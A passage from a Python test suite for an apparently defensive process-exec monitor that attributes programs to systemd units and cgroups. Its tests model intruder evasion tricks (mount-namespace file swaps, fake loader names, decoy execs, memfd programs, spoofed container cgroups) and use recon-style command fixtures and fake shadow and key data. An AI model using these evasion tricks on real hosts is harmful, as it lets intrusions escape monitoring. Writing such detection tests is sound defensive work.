        rec = self.feed(("fork", 100, 2401), ("open", 2401, known), ("open", 2401, dash), ("exec", 2401))[0]
        self.assertEqual((rec["prog"], rec["argv"]), (dash, []))
        self.assertEqual(self.t.count["scripts_unchecked"], 3)
        # whose name is beyond doubt: a start with one file
        self.assertTrue(2301 in self.t.single and 2001 not in self.t.single and 2101 not in self.t.single)
        self.feed(("fork", 2301, 2500), ("fork", 2001, 2501), ("exit", 2301))
        self.assertTrue(2500 in self.t.single and 2501 not in self.t.single and 2301 not in self.t.single)

    def test_the_same_words_are_not_the_same_file(self):
        """a script is named only when the command line's path leads, in the process's own view, to the very file the kernel reported"""
        known, dash, web = "/srv/app/known.sh", "/usr/bin/dash", "/system.slice/web.service"
        self.lab.write(known, "#!/bin/sh\n", 0o755)
        self.assertEqual(self.started(3001, [known, dash], ["/bin/sh", known]), known)          # a real start
        # the trick: a failed exec of the known script; then the process puts another file at that path (in a mount
        # namespace of its own nobody else sees that), and starts sh with the very same words
        self.lab.proc(3002, cgroup=web, exe=dash, argv=["/bin/sh", known], ppid=100)
        self.feed(("fork", 100, 3002), ("open", 3002, known))
        os.rename(self.lab.path(known), self.lab.path("/srv/app/the-real-one"))    # (the file that was opened stays what it is)
        self.lab.write(known, "#!/bin/sh\nid\n", 0o755)
        rec = self.feed(("open", 3002, dash), ("open", 3002, LD), ("exec", 3002))[0]
        self.assertEqual((rec["prog"], rec["files"]), (dash, [known, dash]))
        self.assertEqual(self.t.count["scripts_unchecked"], 0)
        # an event that does not say which file it was: not verified, named by the interpreter, counted
        st = os.stat(self.lab.path(known))
        ident = (st.st_dev, st.st_ino, st.st_uid, st.st_mode)
        for pid, carried, want in ((3003, None, dash), (3004, ident, known), (3005, (ident[0], ident[1] + 1, 0, 0), dash),
                                   (3006, (ident[0] + 1, ident[1], 0, 0), dash)):
            self.lab.proc(pid, cgroup=web, exe=dash, argv=["/bin/sh", known], ppid=100)
            rec = self.feed(("fork", 100, pid), ("open", pid, known, carried), ("open", pid, dash), ("open", pid, LD), ("exec", pid))[0]
            self.assertEqual(rec["prog"], want, carried)
        self.assertEqual(self.t.count["scripts_unchecked"], 1)
        self.assertEqual(self.t.pending, {})
        # the question itself: yes, no, or nobody can say (no identity; the process is gone, and no other view is asked)
        self.assertIs(mod.leads_to(3004, known, ident), True)
        self.assertIs(mod.leads_to(3004, "/srv/app/./x/../known.sh", ident), False)            # (no folder x: .. is no word game)
        self.assertIs(mod.leads_to(3004, "/srv/app/nothing", ident), False)
        self.assertIs(mod.leads_to(3004, known, None), None)
        self.assertIs(mod.leads_to(3999, known, ident), None)
        # never by touching a path under a mount that an account can make, in the view of that process
        os.makedirs(self.lab.path("/home/app/fs"))
        os.symlink(known, self.lab.path("/home/app/fs/link.sh"))
        os.symlink(known, self.lab.path("/srv/app/alias.sh"))
        self.lab.mounts(pid=3010)
        seen = self.lab.touched(lambda: self.assertEqual(self.started(3010, [known, dash], ["/bin/sh", "/home/app/fs/link.sh"]), known))
        self.assertTrue(any(path.startswith(self.lab.path("/home/app/fs")) for path in seen))
        for n, (point, kind) in enumerate((("/home/app/fs", "fuse.x"), ("/home/app/fs", "ext4"), ("/home/app", "fuse"),
                                           ("/home", "nfs4"), ("/home/app/fs/link.sh", "tmpfs"))):
            self.lab.mounts((point, kind), pid=3020 + n)
            seen = self.lab.touched(lambda: self.assertEqual(
                self.started(3020 + n, [known, dash], ["/bin/sh", "/home/app/fs/link.sh"]), dash, (point, kind)))
            self.assertEqual([path for path in seen if path.startswith(self.lab.path(point))], [], (point, kind))
            self.assertIs(mod.leads_to(3020 + n, "/home/app/fs/link.sh", ident), False)
            self.assertIs(mod.leads_to(3020 + n, "/srv/app/alias.sh", ident), True)            # (another way to it is still followed)
        # a view with more mounts than this program reads: nothing in it is touched, the answer is no
        self.lab.proc(3030, cgroup=web, exe=dash, argv=["/bin/sh", "/srv/app/alias.sh"], ppid=100)
        self.lab.write("/proc/3030/mountinfo", "40 21 0:50 / /mnt/x rw - ext4 /dev/x rw\n" * 9000)
        seen = self.lab.touched(lambda: self.assertIs(mod.leads_to(3030, "/srv/app/alias.sh", ident), False))
        self.assertEqual([path for path in seen if path.startswith(self.lab.path("/srv"))], [])
        self.assertEqual(self.t.count["scripts_unchecked"], 1)

    def test_a_file_that_is_only_named_like_the_loader(self):
        """the loader is the loader only in a system folder: a program named ld-linux-x86-64.so.2 in /tmp or a web folder is a program"""
        for n, fake in enumerate(("/tmp/ld-linux-x86-64.so.2", "/var/www/uploads/ld-linux-x86-64.so.2", "/dev/shm/ld-musl-x86_64.so.1",
                                  "/srv/ld.so", "/home/u/ld-2.31.so", "/opt/glibc/lib/ld64.so.2")):
            self.assertFalse(mod.is_loader(fake))
            # gone before /proc can be asked: without the open it would be "unknown", and never judged
            recs = self.feed(("fork", 100, 870 + n), ("open", 870 + n, fake), ("exec", 870 + n))
            self.assertEqual((recs[0]["prog"], recs[0]["files"]), (fake, [fake]))
            # and with the real loader after it (it is a program like any other)
            recs = self.feed(("fork", 100, 890 + n), ("open", 890 + n, fake), ("open", 890 + n, LD), ("exec", 890 + n))
            self.assertEqual((recs[0]["prog"], recs[0]["files"]), (fake, [fake]))
        for real in (LD, "/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2", "/lib64/ld-linux-x86-64.so.2", "/lib/ld-musl-x86_64.so.1",
                     "/usr/lib/aarch64-linux-gnu/ld-linux-aarch64.so.1", "/snap/core22/1/lib/x86_64-linux-gnu/ld-2.35.so",
                     "/usr/lib32/ld-linux.so.2", "/libx32/ld-linux-x32.so.2", "/usr/lib/ld-2.31.so (deleted)"):
            self.assertTrue(mod.is_loader(real), real)
        self.assertFalse(mod.is_loader("/usr/bin/ldd"))
        self.assertFalse(mod.is_loader("/usr/bin/ld"))
        self.assertEqual(self.t.count["unknown"], 0)

    def test_an_exec_that_failed_does_not_lend_its_name(self):
        """a file that a failed exec left behind cannot give its name to the next program of that process"""
        # the trick: try to start a file that cannot be started, then start the real program in the same process
        recs = self.feed(("fork", 100, 800), ("open", 800, "/var/www/uploads/decoy"), ("open", 800, "/usr/bin/nmap"),
                         ("open", 800, LD), ("exec", 800))
        self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/usr/bin/nmap", ["/var/www/uploads/decoy", "/usr/bin/nmap"]))
        recs = self.feed(("fork", 100, 801), ("open", 801, "/srv/app/decoy"), ("open", 801, "/tmp/evil"), ("exec", 801))
        self.assertEqual(recs[0]["prog"], "/tmp/evil")
        # a real script: what runs it is a program that runs scripts, and the script keeps its own name
        for n, interp in enumerate(("/usr/bin/dash", "/usr/bin/bash", "/usr/bin/python3.12", "/usr/bin/perl5.38.2", "/usr/bin/env",
                                    "/usr/bin/php8.3", "/usr/bin/node", "/usr/bin/gawk", "/usr/bin/ruby3.2", "/usr/bin/lua5.4",
                                    "/usr/bin/make", "/usr/bin/busybox", "/usr/bin/sed", "/usr/bin/python3")):
            name = os.path.basename(interp)
            between = ["-f"] if name in ("gawk", "make", "sed") else ["sh"] if name == "busybox" else ["python3"] if name == "env" else []
            self.lab.proc(810 + n, cgroup="/system.slice/web.service", exe=interp, argv=[interp] + between + ["/opt/app/tool"])
            recs = self.feed(("fork", 100, 810 + n), ("open", 810 + n, "/opt/app/tool"), ("open", 810 + n, interp),
                             ("open", 810 + n, LD), ("exec", 810 + n))
            self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/opt/app/tool", ["/opt/app/tool", interp]), interp)
        for name in ("curl", "nmap", "id", "python3x", "shx", "bashful", "env2", "nodejs2", "", "sh.evil", "wget"):
            self.assertIsNone(mod.INTERPRETER.match(name), name)
        # one file, or none: nothing to choose
        recs = self.feed(("fork", 100, 830), ("open", 830, "/usr/bin/id"), ("open", 830, LD), ("exec", 830))
        self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/usr/bin/id", ["/usr/bin/id"]))
        self.lab.proc(831, cgroup="/system.slice/web.service", exe="/mnt/data/tool")
        recs = self.feed(("fork", 100, 831), ("exec", 831))
        self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/mnt/data/tool", []))

    def test_a_program_from_memory(self):
        """only the loader was opened and /proc says memfd: the program is from memory; a file that was only replaced is not"""
        self.lab.proc(220, cgroup="/system.slice/web.service", exe="/memfd:lab (deleted)", argv=["labmem"])
        rec = self.feed(("fork", 100, 220), ("open", 220, LD), ("exec", 220))[0]
        self.assertEqual((rec["prog"], rec["memory"], rec["exe_now"]), ("memory:lab", True, "/memfd:lab (deleted)"))
        # a program that needs no loader: nothing was opened at all
        self.lab.proc(221, cgroup="/system.slice/web.service", exe="/memfd:x y\n (deleted)", argv=["[kworker/0:1]"])
        rec = self.feed(("fork", 100, 221), ("exec", 221))[0]
        self.assertEqual((rec["prog"], rec["memory"]), ("memory:x y?", True))
        # a package update replaced the file in the moment it was started: a normal program
        self.lab.proc(222, cgroup="/system.slice/web.service", exe="/usr/bin/foo (deleted)")
        rec = self.feed(("fork", 100, 222), ("open", 222, LD), ("exec", 222))[0]
        self.assertEqual((rec["prog"], rec["memory"]), ("/usr/bin/foo", False))
        rec = self.feed(("fork", 100, 223), ("open", 223, "/usr/sbin/nginx (deleted)"), ("open", 223, LD), ("exec", 223))[0]
        self.assertEqual((rec["prog"], rec["memory"]), ("/usr/sbin/nginx", False))

    def test_a_file_system_without_a_mark(self):
        """nothing was opened: the path comes from /proc/<pid>/exe; when that is gone too, the exec is unknown"""
        self.lab.proc(230, cgroup="/system.slice/web.service", exe="/mnt/data/tool")
        rec = self.feed(("fork", 100, 230), ("exec", 230))[0]
        self.assertEqual((rec["prog"], rec["exe_now"], rec["memory"]), ("/mnt/data/tool", "/mnt/data/tool", False))
        self.assertEqual(self.t.count["from_proc"], 1)
        rec = self.feed(("fork", 100, 231), ("exec", 231))[0]          # gone, and nothing was opened
        self.assertEqual((rec["prog"], rec["unit"], rec["ppid"]), ("", "web.service", 100))
        self.assertEqual(self.t.count["unknown"], 1)

    def test_gone_before_its_cgroup_can_be_read(self):
        """a process that is gone before its exec is worked through: the unit is its parent's, remembered at the fork"""
        recs = self.feed(("fork", 100, 240), ("open", 240, "/usr/bin/true"), ("open", 240, LD), ("exec", 240), ("exit", 240))
        self.assertEqual((recs[0]["cls"], recs[0]["unit"], recs[0]["prog"], recs[0]["ppid"]),
                         ("service", "web.service", "/usr/bin/true", 100))
        self.assertEqual(mod.argv_of(recs[0]), [])
        # also when its parent is gone too by now: what that one had was remembered at its own fork
        recs = self.feed(("fork", 100, 242), ("fork", 242, 243), ("exit", 242), ("open", 243, "/usr/bin/id"),
                         ("open", 243, LD), ("exec", 243))
        self.assertEqual((recs[0]["unit"], recs[0]["ppid"], recs[0]["prog"]), ("web.service", 242, "/usr/bin/id"))
        # a process nobody knows anything about (gone, no fork message seen, nothing opened)
        recs = self.feed(("exec", 250))
        self.assertEqual((recs[0]["cls"], recs[0]["unit"], recs[0]["ppid"], recs[0]["prog"]), ("other", "", 0, ""))

    def test_the_wrong_order_of_round_1_does_not_come_back(self):
        """a fork message that arrives after the child's open does not throw the open away"""
        recs = self.feed(("open", 300, "/usr/bin/uname"), ("open", 300, LD), ("fork", 100, 300), ("exec", 300))
        self.assertEqual((recs[0]["prog"], recs[0]["unit"], recs[0]["ppid"]), ("/usr/bin/uname", "web.service", 100))
        # the same when the opens were read one loop earlier than the two messages
        self.feed(("open", 301, "/usr/bin/cat"), ("open", 301, LD))
        recs = self.feed(("fork", 100, 301), ("exec", 301))
        self.assertEqual(recs[0]["prog"], "/usr/bin/cat")

    def test_two_execs_of_one_process(self):
        """env, then run-parts in the same process: each exec gets its own file, also when both opens are there already"""
        recs = self.feed(("fork", 100, 310), ("open", 310, "/usr/bin/env"), ("open", 310, LD),
                         ("open", 310, "/usr/bin/run-parts"), ("open", 310, LD), ("exec", 310), ("exec", 310))
        self.assertEqual([r["prog"] for r in recs], ["/usr/bin/env", "/usr/bin/run-parts"])
        self.assertEqual(self.t.pending, {})
        self.assertEqual(self.t.prog[310], "/usr/bin/run-parts")
        # a program that needs no loader, then a normal one
        recs = self.feed(("fork", 100, 311), ("open", 311, "/usr/bin/busybox"), ("exec", 311),
                         ("open", 311, "/usr/bin/id"), ("open", 311, LD), ("exec", 311))
        self.assertEqual([r["prog"] for r in recs], ["/usr/bin/busybox", "/usr/bin/id"])

    def test_systemd_255_starts_a_units_command_in_two_execs(self):
        """systemd 255: systemd-executor, then the real program, in one process: both have parent 1, the unit is read at each exec"""
        self.lab.proc(320, cgroup="/init.scope", ppid=1)
        recs = self.feed(("fork", 1, 320), ("open", 320, "/usr/lib/systemd/systemd-executor"), ("open", 320, LD), ("exec", 320))
        self.lab.proc(320, cgroup="/system.slice/ssh.service")
        recs += self.feed(("open", 320, "/usr/sbin/sshd"), ("open", 320, LD), ("exec", 320))
        self.assertEqual([(r["ppid"], r["cls"], r["unit"], r["prog"]) for r in recs],
                         [(1, "other", "init.scope", "/usr/lib/systemd/systemd-executor"),
                          (1, "service", "ssh.service", "/usr/sbin/sshd")])

    def test_a_process_that_was_moved(self):
        """sshd's process is moved into the login's session: what it starts after that belongs to the session"""
        self.lab.proc(400, cgroup="/system.slice/ssh.service", exe="/usr/sbin/sshd", ppid=1)
        self.feed(("fork", 1, 400), ("open", 400, "/usr/sbin/sshd"), ("open", 400, LD), ("exec", 400))
        self.lab.clock.t += 5
        self.lab.proc(401, cgroup="/system.slice/ssh.service", ppid=400)                    # one connection
        self.feed(("fork", 400, 401))
        self.assertEqual(mod.classify(self.t.cgroup_of(401)), ("service", "ssh.service"))
        self.lab.proc(401, cgroup="/user.slice/user-0.slice/session-7.scope")               # pam_systemd moved it
        self.lab.clock.t += 1
        # 402 is gone before its exec is worked through: its unit is what 401 had at the fork, read then
        recs = self.feed(("fork", 401, 402), ("open", 402, "/usr/bin/id"), ("open", 402, LD), ("exec", 402))
        self.assertEqual((recs[0]["cls"], recs[0]["unit"]), ("session", "session-7.scope"))

    def test_messages_were_lost(self):
        """the kernel dropped messages: the tables are dropped too, and fill again from /proc"""
        self.feed(("fork", 100, 500), ("open", 500, "/usr/bin/sleep"), ("fork", 100, 501))
        self.assertTrue(self.t.parent and self.t.cg and self.t.pending)
        self.feed(("overflow", "proc"))
        self.assertEqual((self.t.parent, self.t.cg, self.t.prog, self.t.pending, self.t.gone), ({}, {}, {}, {}, {}))
        self.assertEqual(self.t.count["overflow_proc"], 1)
        self.lab.proc(502, cgroup="/system.slice/web.service", exe="/usr/bin/id", ppid=100)
        rec = self.feed(("exec", 502))[0]                  # its fork message was among the lost ones
        self.assertEqual((rec["ppid"], rec["unit"], rec["prog"]), (100, "web.service", "/usr/bin/id"))
        self.assertEqual(self.t.chain(502), [100])
        # fanotify's queue ran over: only the waiting opens are dropped
        self.feed(("fork", 100, 503), ("open", 503, "/usr/bin/x"), ("overflow", "fanotify"))
        self.assertEqual(self.t.pending, {})
        self.assertEqual(self.t.parent[503], 100)
        self.assertEqual(self.t.count["overflow_fanotify"], 1)

    def test_the_end_of_a_process(self):
        """an exit drops the process from the tables; the number can be used again; who started whom is kept for a minute"""
        self.feed(("fork", 100, 600), ("open", 600, "/tmp/no-exec-here"), ("exit", 600))
        self.assertNotIn(600, self.t.parent)
        self.assertNotIn(600, self.t.pending)              # a start that failed leaves nothing behind
        self.lab.proc(600, cgroup="/system.slice/other.service", exe="/usr/bin/id", ppid=1)
        rec = self.feed(("fork", 1, 600), ("open", 600, "/usr/bin/id"), ("open", 600, LD), ("exec", 600))[0]
        self.assertEqual((rec["ppid"], rec["unit"], rec["prog"]), (1, "other.service", "/usr/bin/id"))
        # a shell that puts its child in the background and ends: the child still leads back to the service
        self.feed(("fork", 100, 610), ("open", 610, "/usr/bin/dash"), ("open", 610, LD), ("exec", 610),
                  ("fork", 610, 611), ("exit", 610))
        self.assertEqual(self.t.chain(611), [610, 100])
        self.assertEqual(self.t.prog_of(610), "/usr/bin/dash")
        self.assertEqual(self.t.cgroup_of(610), "/system.slice/web.service")
        self.lab.clock.t += 61
        self.t.tidy()
        self.assertEqual(self.t.gone, {})
        self.assertEqual(self.t.chain(611), [610])
        # the tables never grow without end
        self.feed(*[("open", n, "/x") for n in range(1000, 1040)])
        for n in range(40):
            self.t.feed(("open", 1000, "/y%d" % n))
        self.assertEqual(self.t.pending[1000], ["/y%d" % n for n in range(8, 40)])     # 32: the newest are kept
        # when one process opens too many, what lies in a system folder goes first: an intruder's own file is kept
        for n in range(20):
            self.t.feed(("open", 2000, "/srv/own%d" % n))
        for n in range(20):
            self.t.feed(("open", 2000, "/usr/bin/d%d" % n))
        self.assertEqual(self.t.pending[2000], ["/srv/own%d" % n for n in range(20)] + ["/usr/bin/d%d" % n for n in range(8, 20)])
        self.assertEqual((mod.PENDING_MOST, self.t.count["crowded"]), (32, 17))

    def test_names_of_a_process(self):
        """a process is known by the program the watcher saw it start, and by what /proc says it runs"""
        self.lab.proc(700, cgroup="/system.slice/web.service", exe="/usr/bin/python3.12", ppid=100,
                      argv=["/usr/bin/python3", "/usr/bin/gunicorn", "app:app"])
        self.feed(("fork", 100, 700), ("open", 700, "/usr/bin/gunicorn"), ("open", 700, "/usr/bin/python3.12"),
                  ("open", 700, LD), ("exec", 700))
        self.assertEqual(self.t.names_of(700), {"gunicorn", "python3.12"})
        self.assertEqual(self.t.names_of(100), {"node"})
        self.assertEqual(self.t.names_of(99999), set())


class TestUnits(Base):
    def test_every_class(self):
        """every class from real-looking cgroup lines"""
        for cgroup, want in (
                ("/system.slice/nginx.service", ("service", "nginx.service")),
                ("/system.slice/system-getty.slice/getty@tty1.service", ("service", "getty@tty1.service")),
                ("/system.slice/pm2-root.service", ("service", "pm2-root.service")),
                ("/system.slice/system-postgresql.slice/postgresql@16-main.service", ("service", "postgresql@16-main.service")),
                ("/system.slice/cron.service", ("service", "cron.service")),
                # a system service that lives under user.slice
                ("/user.slice/user-0.slice/user-runtime-dir@0.service", ("service", "user-runtime-dir@0.service")),
                ("/user.slice/user-1000.slice/session-3.scope", ("session", "session-3.scope")),
                ("/user.slice/user-0.slice/session-4.scope", ("session", "session-4.scope")),
                ("/user.slice/user-1000.slice/user@1000.service/app.slice/dbus.service", ("user", "user@1000.service")),
                ("/user.slice/user-0.slice/user@0.service/init.scope", ("user", "user@0.service")),
                ("/user.slice/user-0.slice/user@0.service", ("user", "user@0.service")),
                ("/system.slice/docker-0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef.scope", ("container", "container")),
                ("/system.slice/docker-0123456789abcdef.scope/system.slice/nginx.service", ("container", "container")),
                ("/machine.slice/libpod-0123456789abcdef.scope/container", ("container", "container")),
                ("/machine.slice/systemd-nspawn@box.service/payload/system.slice/ssh.service", ("container", "container")),
                ("/kubepods.slice/kubepods-burstable.slice/kubepods-burstable-pod12.slice/cri-containerd-ab12.scope", ("container", "container")),
                ("/system.slice/containerd.service/kubepods-besteffort-pod3/ab12", ("container", "container")),
                ("/docker/0123456789abcdef", ("container", "container")),
                ("/lxc.payload.box/system.slice/cron.service", ("container", "container")),
                ("/system.slice/docker.service", ("service", "docker.service")),
                ("/system.slice/containerd.service", ("service", "containerd.service")),
                ("/init.scope", ("other", "init.scope")),
                ("/", ("other", "")),
                ("", ("other", "")),
                ("/system.slice", ("other", "")),
                ("/user.slice/user-1000.slice", ("other", "")),
                # a session scope is a login only under user.slice
                ("/system.slice/session-3.scope", ("other", "session-3.scope"))):
            self.assertEqual(mod.classify(cgroup), want, cgroup)

    def test_transient_names(self):
        """systemd-run's units have a new name every time: one name for all of them"""
        for cgroup, want in (
                ("/system.slice/run-u17.service", ("service", "run-*.service")),
                ("/system.slice/run-r9455c7ec3fa04f0c8e3a4d2f5a6b7cbd.service", ("service", "run-*.service")),
                ("/system.slice/run-r9455c7ec3fa04f0c8e3a4d2f5a6b7cbd.scope", ("other", "run-*.scope")),
                ("/system.slice/run-1234.scope", ("other", "run-*.scope")),
                ("/system.slice/run-parts.service", ("service", "run-parts.service")),
                ("/system.slice/run-u17x.service", ("service", "run-u17x.service")),
                ("/system.slice/rerun-u17.service", ("service", "rerun-u17.service"))):
            self.assertEqual(mod.classify(cgroup), want, cgroup)

    def test_a_unit_cannot_rename_itself(self):
        """the unit is the first .service of the path: a group a service makes inside its own does not change the name"""
        self.assertEqual(mod.classify("/system.slice/web.service/apt-daily.service"), ("service", "web.service"))
        self.assertEqual(mod.classify("/system.slice/web.service/workers/job.scope"), ("service", "web.service"))
        # odd characters in a name are made harmless before the name is used or shown
        self.assertEqual(mod.classify("/system.slice/we\nb\x1b[1m.service"), ("service", "we?b?[1m.service"))

    def test_a_service_cannot_call_itself_a_container_or_a_users_own(self):
        """a service with Delegate=yes names the groups below its own as it likes: a container's or a user manager's name there changes nothing"""
        for inner in ("user@1000.service", "user@0.service/app.slice/x.service", "user.slice/user-1000.slice/user@1000.service",
                      "docker-0123456789abcdef.scope", "docker/0123456789abcdef", "machine.slice/libpod-0123456789abcdef.scope",
                      "kubepods/besteffort/pod12/ab12", "kubepods.slice/kubepods-pod12.slice/cri-containerd-ab12.scope",
                      "lxc.payload.box", "crio-ab12.scope", "libpod-ab12.scope/container", "cri-containerd-ab12.scope",
                      "user.slice/user-1000.slice/session-3.scope"):
            for outer in ("web.service", "php8.3-fpm.service", "dockerx.service", "mydocker.service", "k3.service", "kube.service",
                          "user@1000.service", "containerd-shim.service"):
                self.assertEqual(mod.classify("/system.slice/%s/%s" % (outer, inner)), ("service", outer), (outer, inner))
        # the user's own systemd is that only where the system puts it: below user.slice
        self.assertEqual(mod.classify("/system.slice/user@1000.service"), ("service", "user@1000.service"))
        self.assertEqual(mod.classify("/user@1000.service/app.slice/x.service"), ("service", "user@1000.service"))
        self.assertEqual(mod.classify("/user.slice/user-1000.slice/user@1000.service/user.slice/docker-ab12.scope"),
                         ("user", "user@1000.service"))
        # the services that do keep containers in groups below their own: there the name counts
        for outer, inner in (("docker.service", "docker/0123456789abcdef"), ("containerd.service", "kubepods-besteffort-pod3/ab12"),
                             ("k3s.service", "kubepods/besteffort/pod12/ab12"), ("k3s-agent.service", "kubepods/burstable/pod1/ab"),
                             ("kubelet.service", "kubepods.slice/kubepods-pod1.slice/cri-containerd-ab.scope"),
                             ("rke2-server.service", "kubepods/pod1/ab"), ("rke2-agent.service", "kubepods/pod1/ab"),
                             ("crio.service", "crio-ab12.scope"), ("podman.service", "libpod-ab12.scope/container"),
                             ("podman-restart.service", "libpod-ab12.scope"), ("lxc.service", "lxc.payload.box"),
                             ("lxc@box.service", "lxc.payload.box/system.slice/cron.service"), ("lxd.service", "lxc.payload.box"),
                             ("snap.lxd.daemon.service", "lxc.payload.box"), ("snap.docker.dockerd.service", "docker/ab12"),
                             ("snap.microk8s.daemon-kubelite.service", "kubepods/burstable/pod1/ab"),
                             ("libvirtd.service", "machine.slice/x"), ("systemd-nspawn@box.service", "machine.slice/payload")):
            self.assertEqual(mod.classify("/system.slice/%s/%s" % (outer, inner)), ("container", "container"), outer)
            # ... and the runtime's own processes, and its groups with other names, stay that service's
            self.assertEqual(mod.classify("/system.slice/" + outer), ("service", outer))
            self.assertEqual(mod.classify("/system.slice/%s/workers/w1" % outer), ("service", outer))
            self.assertEqual(mod.classify("/system.slice/%s/user@1000.service" % outer), ("service", outer))

    def test_the_cgroup_file(self):
        """the cgroup file: one tree (cgroup v2), systemd's own tree on an older set-up, a file that is gone"""
        self.lab.proc(50, raw_cgroup="0::/system.slice/nginx.service\n")
        self.assertEqual(mod.proc_cgroup(50), "/system.slice/nginx.service")
        self.lab.proc(51, raw_cgroup="12:pids:/system.slice/cron.service\n5:cpu,cpuacct:/\n"
                                     "1:name=systemd:/system.slice/cron.service\n0::/\n")
        self.assertEqual(mod.proc_cgroup(51), "/system.slice/cron.service")
        self.lab.proc(52, raw_cgroup="15:name=systemd:/init.scope\n14:misc:/\n13:rdma:/\n")
        self.assertEqual(mod.proc_cgroup(52), "/init.scope")
        self.lab.proc(53, raw_cgroup="0::/\n")
        self.assertEqual(mod.proc_cgroup(53), "/")
        # the kernel writes one line of a kind: a second one cannot rename the unit
        self.lab.proc(59, raw_cgroup="0::/system.slice/web.service\n0::/system.slice/apt-daily.service\n")
        self.assertEqual(mod.proc_cgroup(59), "/system.slice/web.service")
        self.lab.proc(54, raw_cgroup="what is this\n\n::\n")
        self.assertEqual(mod.proc_cgroup(54), "")
        self.assertEqual(mod.proc_cgroup(55), "")
        self.assertEqual(mod.classify(mod.proc_cgroup(55)), ("other", ""))
        # the parent of a process, also when its name holds a bracket and spaces
        self.lab.proc(56, ppid=4711)
        self.assertEqual(mod.proc_ppid(56), 4711)
        self.assertEqual(mod.proc_ppid(57), 0)
        self.lab.write("/proc/58/stat", "garbage")
        self.assertEqual(mod.proc_ppid(58), 0)

    def test_the_command_line_of_a_process(self):
        """the command line: at most 4096 bytes, and of an argument that the limit cut off only its whole words"""
        self.lab.proc(60, argv=["sh", "-c", "id; uname -a"])
        self.assertEqual(mod.proc_argv(60), ["sh", "-c", "id; uname -a"])
        self.assertEqual(mod.proc_argv(61), [])            # gone
        self.lab.write("/proc/62/cmdline", b"")            # a thread of the kernel has none
        self.assertEqual(mod.proc_argv(62), [])
        self.lab.write("/proc/63/cmdline", b"nginx: worker process\0\0\0\0\0\0\0")      # a program that wrote its own
        self.assertEqual(mod.proc_argv(63), ["nginx: worker process"])
        self.lab.write("/proc/64/cmdline", b"caf\xc3\xa9\0\xff\xfe x\0")
        self.assertEqual(mod.proc_argv(64), ["caf" + chr(233), chr(0xfffd) * 2 + " x"])
        self.lab.proc(65, argv=["a%d" % n for n in range(200)])
        self.assertEqual(len(mod.proc_argv(65)), 64)
        long = "curl -s https://example.com/x " * 200       # 6000 characters of shell text
        self.lab.proc(66, argv=["sh", "-c", long])
        got = mod.proc_argv(66)
        self.assertEqual(got[:2], ["sh", "-c"])
        self.assertTrue(long.startswith(got[2] + " "))     # cut at a blank: no word of it is cut in two
        self.assertTrue(4000 < len(got[2]) <= 4096 - 6)
        # The rule that hides passwords must see a word to its end. A cut here would leave
        # https://user:12345 standing, and that looks like a host and a port.
        secret = "https://user:12345" + "6" * 5000 + "@example.com/"
        self.lab.proc(67, argv=["./tool", secret])
        self.assertEqual(mod.proc_argv(67), ["./tool"])
        self.lab.proc(68, argv=["sh", "-c", "curl " + secret])
        self.assertEqual(mod.proc_argv(68), ["sh", "-c", "curl"])
        self.lab.proc(69, argv=["./tool", "x" * 4088])     # 4096 bytes with the two ends: whole
        self.assertEqual(mod.proc_argv(69), ["./tool", "x" * 4088])
        self.assertEqual(mod.ARGV_MAX, 4096)

    def test_the_left_out_list(self):
        """auto_sec's own units and the updaters are left out of "something new"; other units are not"""
        for unit in ("auto-sec-alert.service", "auto-sec-breakin-watch.service", "auto-sec-notify@auto-sec-alert.service.service",
                     "autosec-apt.service", "cve-watch.service", "cve-watch.timer", "apt-daily.service",
                     "apt-daily-upgrade.service", "unattended-upgrades.service", "packagekit.service", "snapd.service",
                     "snapd.seeded.service", "dpkg-db-backup.service", "update-notifier-download.service",
                     "update-notifier-motd.service", "ua-timer.service", "ubuntu-advantage.service", "esm-cache.service",
                     "apt-news.service", "fwupd.service", "fwupd-refresh.service", "man-db.service"):
            self.assertTrue(mod.unit_in(unit, mod.LEFT_OUT), unit)
        for unit in ("nginx.service", "cron.service", "pm2-root.service", "my-auto-sec-thing.service", "snapd-x.service",
                     "apt-daily.timer", "xapt-daily.service", "ssh.service", "run-*.service"):
            self.assertFalse(mod.unit_in(unit, mod.LEFT_OUT), unit)

    def test_the_owners_globs(self):
        """ignore_units: names and globs with * and ?"""
        pats = ["backup-job.service", "my-*.service", "ci-runner?.service", "run-*.service"]
        for unit in ("backup-job.service", "my-.service", "my-app.service", "ci-runner1.service", "run-*.service"):
            self.assertTrue(mod.unit_in(unit, pats), unit)
        for unit in ("backup-job2.service", "My-app.service", "ci-runner10.service", "nginx.service", "my-app.scope"):
            self.assertFalse(mod.unit_in(unit, pats), unit)


# A made-up key: its 32 bytes are 0, 1, 2, ... 31. `ssh-keygen -lf` prints for it:
#   256 SHA256:ZkAslGjFiUHdGf/WUL8rQvkib4PTvQatUV0OUQSncCA lab@example.com (ED25519)
KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f lab@example.com"
KEY_FP = "ZkAslGjFiUHdGf/WUL8rQvkib4PTvQatUV0OUQSncCA"
# made-up password fields: none of them is a real hash
ROOT_PW = "$6$labsaltROOT$" + "r00tHASHr00tHASH" * 5
DEPLOY_PW = "$6$labsaltDEPL$" + "depl0yHASHdepl0y" * 5
NEW_PW = "$y$j9T$labsaltNEW$" + "n3wHASHn3wHASHn3" * 3
PASSWD = ("root:x:0:0:root:/root:/bin/bash\n"
          "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
          "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
          "deploy:x:1000:1000:Deploy,,,:/home/deploy:/bin/bash\n")
GROUP = "root:x:0:\nadm:x:4:syslog\nsudo:x:27:deploy\nwww-data:x:33:\ndeploy:x:1000:\n"
SHADOW = ("root:%s:19700:0:99999:7:::\ndaemon:*:19700:0:99999:7:::\nwww-data:*:19700:0:99999:7:::\n"
          "deploy:%s:19700:0:99999:7:::\n" % (ROOT_PW, DEPLOY_PW))


def blob(*parts):
    out = b""
    for part in parts:
        out += struct.pack(">I", len(part)) + part
    return out


def made_key(kind, seed, comment=""):
    """A made-up public key line of a type, and the fingerprint ssh-keygen would print (worked out here by hand)."""
    if kind == "ssh-rsa":
